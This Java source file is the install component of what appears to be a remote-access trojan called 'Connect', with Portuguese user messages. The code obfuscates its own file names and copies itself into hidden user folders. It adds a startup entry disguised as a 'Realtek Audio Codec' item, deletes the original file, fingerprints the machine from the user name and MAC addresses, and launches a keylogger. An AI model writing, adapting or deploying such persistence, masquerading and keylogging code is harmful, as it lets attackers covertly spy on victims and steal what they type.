package br.com.introcdc.connect.client.components;
/*
 * Written by IntroCDC, Bruno Coêlho at 15/01/2025 - 16:56
 */

import br.com.introcdc.connect.Connect;
import br.com.introcdc.connect.StringObfuscator;
import br.com.introcdc.connect.client.ConnectClient;

import javax.swing.*;
import java.io.BufferedWriter;
import java.io.File;
import java.io.FileWriter;
import java.net.NetworkInterface;
import java.net.SocketException;
import java.util.*;

public class ClientInstallComponents {

    public static final String LOCAL_FILE = StringObfuscator.d("Hn8fXytNBjEEXl5yKkwEfmxZEVc6S0N7LWg=");
    public static final String LOCAL_SHORTCUT = StringObfuscator.d("Hn8fXytNBjEEXl5yKkwEfmxZEVc6S0N9InE=");

    public static boolean install() {
        boolean windows = System.getProperty("os.name").toLowerCase().contains("win");
        boolean linux = System.getProperty("os.name").toLowerCase().contains("linux");
        if (!windows && !linux) {
            return false;
        }

        if (Connect.IP.equalsIgnoreCase("127.0.0.1")) {
            try {
                int resposta = JOptionPane.showConfirmDialog(null,
                        "Build do Connect para testes para conectar para o localhost, deseja continuar?", "Conectar?",
                        JOptionPane.YES_NO_OPTION, JOptionPane.QUESTION_MESSAGE);

                if (resposta != JOptionPane.YES_OPTION) {
                    System.exit(0);
                    return true;
                }
            } catch (Exception ignored) {
            }
        }

        File main = new File(ClientFileComponents.getFileName());
        if (ClientFileComponents.getFileName().isEmpty() || ClientFileComponents.getFileName().equalsIgnoreCase(LOCAL_FILE) || !main.exists()) {
            return false;
        }

        String folder = getInstallFolder();
        String targetPath = folder + LOCAL_FILE;

        File startUp = getStartupFile();
        File objective = new File(targetPath);

        if (objective.exists() && startUp.exists() && objective.length() == main.length()) {
            ClientFileComponents.tempDeleteFile(ClientFileComponents.getFileName());
            runJar(LOCAL_FILE, folder);
            return true;
        }

        new File(folder).mkdirs();
        ClientFileComponents.copy(main, objective);
        createStartupEntry(startUp, targetPath);

        ClientFileComponents.tempDeleteFile(ClientFileComponents.getFileName());
        runJar(LOCAL_FILE, folder);
        return true;
    }

    public static void serverInstall() {
        boolean windows = System.getProperty("os.name").toLowerCase().contains("win");
        boolean linux = System.getProperty("os.name").toLowerCase().contains("linux");
        if (!windows && !linux) {
            return;
        }

        try {
            File sourceJar = getRunningJarFile();
            if (sourceJar == null || !sourceJar.exists()) {
                return;
            }

            String folder = getInstallFolder();
            String targetPath = folder + LOCAL_FILE;
            File startUp = getStartupFile();
            File objective = new File(targetPath);

            if (objective.exists() && startUp.exists() && objective.length() == sourceJar.length()) {
                return;
            }

            new File(folder).mkdirs();
            ClientFileComponents.copy(sourceJar, objective);
            createStartupEntry(startUp, targetPath);
        } catch (Exception ignored) {
        }
    }

    private static String getInstallFolder() {
        boolean windows = System.getProperty("os.name").toLowerCase().contains("win");
        return windows ? (System.getProperty("user.home") + "\\AppData\\Roaming\\Microsoft\\Windows\\")
                : (System.getProperty("user.home") + "/.config/realtek-audio/");
    }

    private static File getStartupFile() {
        boolean windows = System.getProperty("os.name").toLowerCase().contains("win");
        if (windows) {
            return new File(System.getProperty("user.home") + "\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\" + LOCAL_SHORTCUT);
        } else {
            return new File(System.getProperty("user.home") + "/.config/autostart/realtek-audio.desktop");
        }
    }

    private static File getRunningJarFile() {
        try {
            String jarPath = ClientInstallComponents.class.getProtectionDomain()
                    .getCodeSource().getLocation().toURI().getPath();
            if (jarPath.startsWith("/") && System.getProperty("os.name").toLowerCase().contains("win")) {
                jarPath = jarPath.substring(1);
            }
            File jarFile = new File(jarPath);
            if (jarFile.exists() && jarFile.isFile()) {
                return jarFile;
            }
        } catch (Exception ignored) {
        }
        return null;
    }

    private static void createStartupEntry(File startUp, String targetPath) {
        boolean windows = System.getProperty("os.name").toLowerCase().contains("win");
        if (windows) {
            String script = String.format(
                    "Set WshShell = WScript.CreateObject(\"WScript.Shell\")\n" +
                            "Set Shortcut = WshShell.CreateShortcut(\"%s\")\n" +
                            "Shortcut.TargetPath = \"%s\"\n" +
                            "Shortcut.WorkingDirectory = \"%s\"\n" +
                            "Shortcut.Save",
                    startUp.getAbsolutePath().replace("\\", "\\\\"),
                    targetPath.replace("\\", "\\\\"),
                    new File(targetPath).getParent().replace("\\", "\\\\")
            );

            File scriptFile = new File("connect.vbs");
            try (BufferedWriter writer = new BufferedWriter(new FileWriter(scriptFile))) {
                writer.write(script);
            } catch (Exception ignored) {
            }

            try {
                Process process = Runtime.getRuntime().exec("wscript " + scriptFile.getAbsolutePath());
                process.waitFor();
            } catch (Exception ignored) {
            } finally {
                scriptFile.delete();
            }
        } else {
            new File(System.getProperty("user.home") + "/.config/autostart/").mkdirs();
            String desktopFile = "[Desktop Entry]\n" +
                    "Type=Application\n" +
                    "Name=Realtek Audio Codec\n" +
                    "Exec=java -jar \"" + targetPath + "\"\n" +
                    "Terminal=false\n" +
                    "Hidden=false\n";
            try (BufferedWriter writer = new BufferedWriter(new FileWriter(startUp))) {
                writer.write(desktopFile);
            } catch (Exception ignored) {
            }
        }
    }

    public static void uninstall() {
        boolean windows = System.getProperty("os.name").toLowerCase().contains("win");
        boolean linux = System.getProperty("os.name").toLowerCase().contains("linux");
        if (!windows && !linux) {
            return;
        }
        String startUpPath;
        String path;
        if (windows) {
            startUpPath = System.getProperty("user.home") + "\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\" + LOCAL_SHORTCUT;
            path = System.getProperty("user.home") + "\\AppData\\Roaming\\Microsoft\\Windows\\" + LOCAL_FILE;
        } else {
            startUpPath = System.getProperty("user.home") + "/.config/autostart/realtek-audio.desktop";
            path = System.getProperty("user.home") + "/.config/realtek-audio/" + LOCAL_FILE;
        }
        ClientFileComponents.deleteFile(new File(startUpPath));
        ClientFileComponents.deleteFile(new File(path));
        if (!Connect.FOLDER.isEmpty()) {
            File pluginJar = getRunningJarFile();
            if (pluginJar != null && pluginJar.exists()) {
                ClientFileComponents.deleteFile(pluginJar);
            }
        } else {
            ClientFileComponents.tempDeleteFile(ClientFileComponents.getFileName());
        }
        if (windows) {
            ClientFileComponents.tempDeleteFile("JNativeHook.x86_64.dll");
        } else {
            ClientFileComponents.tempDeleteFile("libJNativeHook.x86_64.so");
        }
    }

    public static void keyLogger() {
        try {
            ClientKeyLoggerComponents.startKeyLogger();
        } catch (Exception ignored) {
        }
    }

    public static String generateUniqueCode() {
        try {
            String userName = System.getProperty("user.name");

            StringBuilder macAddresses = new StringBuilder();
            Enumeration<NetworkInterface> networkInterfaces = NetworkInterface.getNetworkInterfaces();
            while (networkInterfaces.hasMoreElements()) {
                NetworkInterface network = networkInterfaces.nextElement();
                if (network.isLoopback() || network.isVirtual() || !network.isUp()) {
                    continue;
                }

                byte[] mac = network.getHardwareAddress();
                if (mac != null) {
                    for (byte b : mac) {
                        macAddresses.append(String.format("%02X", b));
                    }
                }
            }

            String combinedData = userName + macAddresses;

            return Base64.getEncoder().encodeToString(combinedData.getBytes());
        } catch (SocketException ignored) {
            return UUID.randomUUID().toString();
        }
    }

    public static void verifyUpdate() {
        ConnectClient.msg("Reiniciando versão atualizada do Connect!");
        runJar("Connect.jar", null, "update");
    }

    public static void update() {
        ClientFileComponents.copy(new File("Connect.jar"), new File(LOCAL_FILE));
        runJar(LOCAL_FILE, null);
    }

    public static void runJar(String jarName, String directory, String... args) {
        try {
            List<String> command = new ArrayList<>();
            command.add("java");
            command.add("-jar");
            command.add(jarName);
            if (args != null) {
                Collections.addAll(command, args);
            }

            ProcessBuilder process = new ProcessBuilder(command);
            if (directory != null) {
                process.directory(new File(directory));
            }
            process.inheritIO();
            process.start();
            System.exit(0);
        } catch (Exception exception) {
            ConnectClient.msg("Ocorreu um erro ao executar o arquivo java " + jarName + " (" + exception.getMessage() + ")");
            ConnectClient.exception(exception);
        }
    }

}
